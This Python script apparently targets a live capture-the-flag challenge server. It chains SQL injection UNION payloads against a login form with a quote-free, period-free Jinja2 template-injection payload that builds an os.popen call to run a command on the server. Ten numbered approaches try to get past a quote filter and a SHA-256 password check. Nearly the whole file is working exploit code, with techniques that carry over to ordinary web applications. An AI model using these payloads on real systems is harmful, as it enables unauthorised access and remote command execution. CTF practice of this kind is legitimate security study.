#!/usr/bin/env python3
"""
Test various bypass approaches against the live server.
"""
import hashlib
import requests
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "no-quotes-3-ee6969ca0bfbd43a.chals.uoftctf.org"
BASE_URL = f"https://{HOST}"

# SSTI payload (no quotes or periods)
SSTI_PAYLOAD = '{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}{%set ar=p[15]~p[14]~p[10]~p[27]%}{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}{%set ritems=(request|attr(ar)|attr(it)()|list)%}{%set b=ritems[0][0]%}{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}'

SSTI_HEX = SSTI_PAYLOAD.encode().hex()

def test_login(username, password, name=""):
    """Test a login attempt"""
    session = requests.Session()
    try:
        r = session.post(
            f"{BASE_URL}/login",
            data={"username": username, "password": password},
            allow_redirects=False,
            timeout=10
        )

        if r.status_code == 302:
            # Follow redirect to /home
            r2 = session.get(f"{BASE_URL}/home?b=1", timeout=10)
            print(f"[SUCCESS] {name}")
            print(f"  Response: {r2.text[:500]}")
            return True
        else:
            result = "WAF" if "quotes" in r.text.lower() else "Invalid"
            print(f"[FAIL] {name}: {result}")
            return False
    except Exception as e:
        print(f"[ERROR] {name}: {e}")
        return False

print(f"Testing against: {BASE_URL}")
print("=" * 60)

# Test 1: Check if server is up
try:
    r = requests.get(f"{BASE_URL}/", timeout=10)
    print(f"Server status: {r.status_code}")
except Exception as e:
    print(f"Server unreachable: {e}")
    sys.exit(1)

print("\n" + "=" * 60)
print("Testing various SQL injection approaches")
print("=" * 60)

# Approach 1: Using CONVERT to ensure string type matching
# And SHA2 to compute hash dynamically
print("\n--- Approach 1: CONVERT + SHA2 ---")

# If we can make row[1] = SHA2 of our password using SQL...
# But the password IS the injection, so it's still a quine
# Let's try anyway with a known value

# What if we use SHA2 of a simpler string?
simple_pwd = "x"
simple_hash = hashlib.sha256(simple_pwd.encode()).hexdigest()
# Check if password = 'x' works (it won't, but let's see the error)
test_login("test", "x", "Simple password test")

# Approach 2: Test if CONVERT helps with type matching
print("\n--- Approach 2: CONVERT for string matching ---")
# The username check needs username == row[0]
# row[0] comes from UNION SELECT which might be bytes
# Using CONVERT to ensure it's a string

password = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), SHA2(0x78, 256)-- -"
# 0x78 = 'x'
test_login(SSTI_PAYLOAD, password, "CONVERT + SHA2('x')")

# Approach 3: What if we pass empty password via different encoding?
print("\n--- Approach 3: Testing with NULL bytes ---")
# MySQL might truncate at NULL byte
# password = "\x00real_injection"
# Python sees full string, MySQL might see empty
null_injection = "\x00" + f") UNION SELECT 0x{SSTI_HEX}, 0x{'00'*32}-- -"
test_login(SSTI_PAYLOAD, null_injection, "NULL prefix injection")

# Approach 4: What if we can use a subquery to compute SHA2 of the full password?
print("\n--- Approach 4: Dynamic SHA2 computation ---")

# The trick: what if MySQL's SHA2 of our injection matches Python's sha256?
# password = ) UNION SELECT 0x..., SHA2(PASSWORD_VAR, 256)-- -
# where PASSWORD_VAR somehow references our password

# We can't reference the password directly, but what about:
# Using @var or similar?

# Actually, let's try using the current_query approach (doesn't exist in MySQL)
# But what about:
password = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), SHA2(CURRENT_USER(), 256)-- -"
test_login(SSTI_PAYLOAD, password, "SHA2 of CURRENT_USER (just testing)")

# Approach 5: What if we use UNHEX to decode a hex string?
print("\n--- Approach 5: UNHEX + SHA2 ---")
password = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), LOWER(SHA2(0x, 256))-- -"
test_login(SSTI_PAYLOAD, password, "SHA2 of empty hex")

# Approach 6: What if we use CONCAT to build the password representation?
print("\n--- Approach 6: Using CONCAT ---")
# Split the injection into parts and let SQL concatenate
# This doesn't solve the quine but might reveal behavior

# What if we compute the hash using SQL injection that references password field?
# password = ) UNION SELECT 0x..., (SELECT SHA2(password, 256) FROM users LIMIT 1)-- -
password = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), (SELECT SHA2(password, 256) FROM users LIMIT 1)-- -"
test_login(SSTI_PAYLOAD, password, "SHA2 of test user's password from DB")

# Approach 7: What if we use the literal password value from DB?
# DB has password = 'test' (plaintext)
# If we make row[1] = 'test', we need sha256(our_password) = 'test'
# This is impossible (preimage attack)
# But what if we use the actual password hash somehow?

print("\n--- Approach 7: Using actual test password ---")
# What if we just login as test user with their stored password?
# DB has password='test', but check is sha256(password) == row[1]
# sha256('test') != 'test', so test user can't login normally!
test_login("test", "test", "Test user login")

# Approach 8: What if the hash IS in the database already?
print("\n--- Approach 8: Using DB password directly ---")
password = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), (SELECT password FROM users WHERE username=0x74657374)-- -"
# 0x74657374 = 'test'
test_login(SSTI_PAYLOAD, password, "Using test user password as hash")

# Approach 9: What about BINARY comparison?
print("\n--- Approach 9: BINARY string for exact matching ---")
password = f") UNION SELECT BINARY 0x{SSTI_HEX}, SHA2(0x, 256)-- -"
test_login(SSTI_PAYLOAD, password, "BINARY prefix")

# Approach 10: Let's compute and try the actual required hash
print("\n--- Approach 10: Pre-computed hash iteration ---")
# Try a few iterations of the hash function to see if there's a pattern
prefix = f") UNION SELECT CONVERT(0x{SSTI_HEX} USING utf8), 0x"
suffix = "-- -"

h = "0" * 64  # Start with zeros
for i in range(5):
    password = f"{prefix}{h}{suffix}"
    actual_hash = hashlib.sha256(password.encode()).hexdigest()
    print(f"  Iter {i}: embedded={h[:16]}... actual={actual_hash[:16]}...")
    h = actual_hash

# Try the last computed hash
password = f"{prefix}{h}{suffix}"
test_login(SSTI_PAYLOAD, password, f"Hash iteration {h[:16]}...")

print("\n" + "=" * 60)
print("Testing complete")
